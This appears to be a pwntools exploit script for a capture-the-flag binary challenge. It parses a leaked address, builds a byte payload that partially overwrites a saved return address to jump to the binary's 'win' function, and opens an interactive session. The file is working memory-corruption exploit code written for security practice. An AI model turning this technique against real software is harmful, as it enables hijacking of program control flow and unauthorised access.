from pwn import *

binary_name = "./chall"
remote_name = "localhost"
remote_port = 10004
libc_name = "libc.so.6"

context.terminal = ["tmux", "splitw", "-h"]

REMOTE = 0
LOCAL = 1
DEBUG = 2


def conn(exploit_target=0) -> remote | process:
    if exploit_target == 0:
        return remote(remote_name, remote_port)

    if exploit_target == 1:
        return process(binary_name)

    if exploit_target == 2:
        return gdb.debug(
            binary_name,
            gdbscript="""
        b main
        b *vuln+168
        c
        """,
        )

    return remote(remote_name, remote_port)


io = conn(exploit_target=REMOTE)

elf = ELF(binary_name)
# libc = ELF(libc_name)

# rop = ROP(elf)
# pop_rdi = rop.find_gadget(["pop rdi", "ret"]).address


def exploit(io: remote | process):
    try:
        io.recvuntil(b"swap point is ")
        swap_point = int(io.readline()[:-1], 16)

        swap_point_offset = 0x10
        return_addr_offset = 0x18
        swap_num = 0x30

        print(hex(swap_point))

        payload = b"a" * swap_point_offset
        for i in range(swap_num - swap_point_offset - 2):
            payload += p8((swap_point - i - 1) & 0xFF)

        payload += p8(
            (swap_point + return_addr_offset - (swap_num - swap_point_offset - 2) - 1)
            & 0xFF
        )
        payload += p8((elf.symbols["win"] + 1) & 0xFF)

        assert len(payload) == swap_num
        assert swap_point & 0xFF <= 0xFF - (
            return_addr_offset - (swap_num - swap_point_offset - 2) - 1
        )

        io.sendlineafter(b": ", payload)

        # io.sendlineafter(b": ", str(len(payload)).encode())s

        # io.sendline(b"echo test")
        # io.recvuntil(b"test")

        io.interactive()
        return 0
    except Exception as e:
        print(e)
        return 1


exploit(io)

# while True:
#     io = conn(exploit_target=DEBUG)
#     if exploit(io):
#         io.close()
#         continue
#     else:
#         break
